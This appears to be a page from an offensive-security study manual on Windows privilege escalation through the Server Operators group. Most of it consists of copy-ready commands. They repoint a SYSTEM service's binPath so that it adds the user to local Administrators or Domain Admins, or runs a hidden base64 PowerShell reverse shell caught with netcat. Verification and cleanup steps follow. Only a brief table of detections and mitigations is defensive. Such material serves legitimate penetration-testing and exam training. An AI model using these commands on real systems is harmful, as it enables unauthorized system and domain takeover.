# 09 — Server Operators Privilege Escalation
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ WINPE_HUB]]

> [!TLDR]
> **WHEN:** Your user is a member of the `Server Operators` group (common on Domain Controllers or member servers).
>
> **FLOW:** ENUMERATE SERVICES → VERIFY `SERVICE_ALL_ACCESS` → MODIFY `binPath` → START SERVICE → LOCAL ADMIN / SYSTEM
>
> **PRIMARY CHECKS:** `whoami /groups`, `sc qc`, `sc config`, `PsService.exe`
>
> **GOAL:** Leverage full control over local services to modify the binary path, execute arbitrary commands as `NT AUTHORITY\SYSTEM`, and gain local administrator or Domain Admin access.

---

## 🎯 OBJECTIVE

Exploit the `SERVICE_ALL_ACCESS` permission granted to the `Server Operators` group. By modifying the `binPath` of a service running as `LocalSystem` and triggering its execution, you can bypass standard privilege boundaries and escalate to full system control.

---

# 🔎 01 — DISCOVERY

## Automated

```powershell
# WinPEAS will flag this group membership
.\winPEAS.exe quiet cmd

# Check current group memberships
whoami /groups | findstr "Server Operators"
```

## Manual

### Service & Permission Enumeration

```cmd
# List all services and their names
sc query state= all | findstr "SERVICE_NAME"

# Query a specific service's configuration (e.g., AppReadiness)
sc qc AppReadiness

# Check service permissions (Requires PsService.exe from Sysinternals)
.\PsService.exe security AppReadiness
# Look for: [ALLOW] BUILTIN\Server Operators -> All (SERVICE_ALL_ACCESS)
```

> [!CHECK]  
> **Look for:**
> - Membership in `BUILTIN\Server Operators`.
> - Services running as `LocalSystem` or `NT AUTHORITY\SYSTEM`.
> - `SERVICE_ALL_ACCESS` granted to `Server Operators` or your specific user.
> - Services that are safe to start/stop without crashing the OS (e.g., `AppReadiness`, `Themes`, `BITS`).

---

# 🧭 02 — DECISION TREE

```text
                     SERVER OPERATORS GROUP
                          │
                          ▼
                 Enumerate Services (sc query)
                          │
                          ▼
                 Identify Target Service
                 (Runs as SYSTEM, Safe to restart)
                          │
                          ▼
                 Check Permissions (PsService)
                          │
                          ▼
                 Have SERVICE_ALL_ACCESS?
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Modify binPath  Find Another Service
              (sc config)           │
                    │               ▼
                    ▼         Check SeBackupPrivilege
              Start Service         │
              (sc start)            ▼
                    │         Backup SAM/NTDS
                    ▼               │
              Expected Failure      ▼
              (Error 1053)    Extract Hashes
                    │
                    ▼
              Verify Local Admin / SYSTEM
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — Local Administrator Addition

> [!WHEN]  
> You need to escalate from `Server Operators` to local `Administrator` on the current machine.

### EXPLOIT
```cmd
# 1. Modify the service binary path to execute a net localgroup command
sc config AppReadiness binPath= "cmd /c net localgroup Administrators <YOUR_USER> /add"

# 2. Trigger the service to start
sc start AppReadiness

# Note: This will likely return "FAILED 1053: The service did not respond..."
# THIS IS EXPECTED. The command executed before the service timeout occurred.
```

### VERIFY
```cmd
# Check if the user was successfully added
net localgroup Administrators
```

---

## Attack Vector 2 — Reverse Shell Execution

> [!WHEN]  
> You need a direct `SYSTEM` shell rather than just local admin rights (e.g., for further lateral movement).

### EXPLOIT
```cmd
# 1. Generate a base64 encoded PowerShell reverse shell payload
# (On attack machine: msfvenom or msfvenom -p windows/x64/shell_reverse_tcp ... | base64)

# 2. Modify service to execute the payload
sc config AppReadiness binPath= "cmd /c powershell -nop -w hidden -e <BASE64_PAYLOAD>"

# 3. Start the service
sc start AppReadiness
```

### NEXT
Catch the reverse shell on your attack machine listener (`nc -lvnp 4444`).

---

## Attack Vector 3 — Domain Admin Escalation

> [!WHEN]  
> The target is a Domain Controller, and you want to escalate to Domain Admin directly.

### EXPLOIT
```cmd
# Modify service to add user to Domain Admins group
sc config AppReadiness binPath= "cmd /c net group \"Domain Admins\" <YOUR_USER> /add /domain"

# Start the service
sc start AppReadiness

# Verify domain group membership
net group "Domain Admins" /domain
```

---

## Attack Vector 4 — SeBackupPrivilege Abuse (Alternative)

> [!WHEN]  
> Service manipulation is monitored or blocked, but you retain `SeBackupPrivilege` (also granted to Server Operators).

### EXPLOIT
```cmd
# Use diskshadow to create a shadow copy of C:
# (See "Built-In Groups" module for full DiskShadow + SeBackupPrivilege workflow)
```

---

# 🧪 04 — VERIFICATION

After exploitation:

```cmd
# Verify local admin status
net localgroup Administrators

# Verify SYSTEM shell (if reverse shell was used)
whoami
whoami /priv

# Verify Domain Admin status (if DC)
net group "Domain Admins" /domain
```

> [!SUCCESS]  
> You have successfully escalated privileges via service manipulation.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Leaving modified service paths is a major forensic artifact and will break the service permanently.

### Action
```cmd
# 1. Restore the original binary path
sc config AppReadiness binPath= "C:\Windows\System32\svchost.exe -k AppReadiness -p"

# 2. Remove the user from the Administrators group (if added)
net localgroup Administrators <YOUR_USER> /delete

# 3. Stop the service to reset its state
sc stop AppReadiness
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
SERVER OPERATORS ESCALATION
│
├── Verify Group (whoami /groups)
├── Find Target Service (sc query / PsService)
├── Modify binPath (sc config <svc> binPath= "cmd /c <payload>")
├── Trigger Execution (sc start <svc>)
├── Ignore Error 1053 (Command already ran)
└── Verify Escalation & Cleanup
```

---

# ⚡ 07 — QUICK REFERENCE

|Goal|Command|
|---|---|
|Check Group|`whoami /groups \| findstr "Server Operators"`|
|Query Service|`sc qc <ServiceName>`|
|Check Perms|`.\PsService.exe security <ServiceName>`|
|Modify Path (Add Admin)|`sc config <Svc> binPath= "cmd /c net localgroup Administrators forend /add"`|
|Modify Path (Rev Shell)|`sc config <Svc> binPath= "cmd /c powershell -e <b64>"`|
|Trigger Service|`sc start <ServiceName>`|
|Restore Path|`sc config <Svc> binPath= "<ORIGINAL_PATH>"`|

---

# 🛡️ 08 — DEFENSIVE NOTES

|Attack Vector|Detection|Mitigation|
|---|---|---|
|Service Modification|Event ID 7040 (Service start type changed) / 4657 (Registry)|Restrict `Server Operators` membership; Monitor `binPath` changes|
|Local Group Change|Event ID 4732 (Member added to security-enabled local group)|Alert on additions to `Administrators` or `Remote Desktop Users`|
|Reverse Shell|Event ID 4688 (`powershell.exe` spawned by `services.exe`)|Implement Constrained Language Mode (CLM); AppLocker|

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **Server Operators is a stealthy path to SYSTEM.** Unlike `Backup Operators` which requires complex shadow copy maneuvers, `Server Operators` can directly manipulate service configurations. The inevitable `Error 1053` on `sc start` is a feature, not a bug—the command executes before the service manager realizes it failed to start properly.

> [!TLDR]  
> **1. Find Service → 2. `sc config binPath` → 3. `sc start` → 4. Ignore Error 1053 → 5. Verify → 6. Restore Original Path.**

---

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ WINPE_HUB]]  ·  Manual home → [[README]]

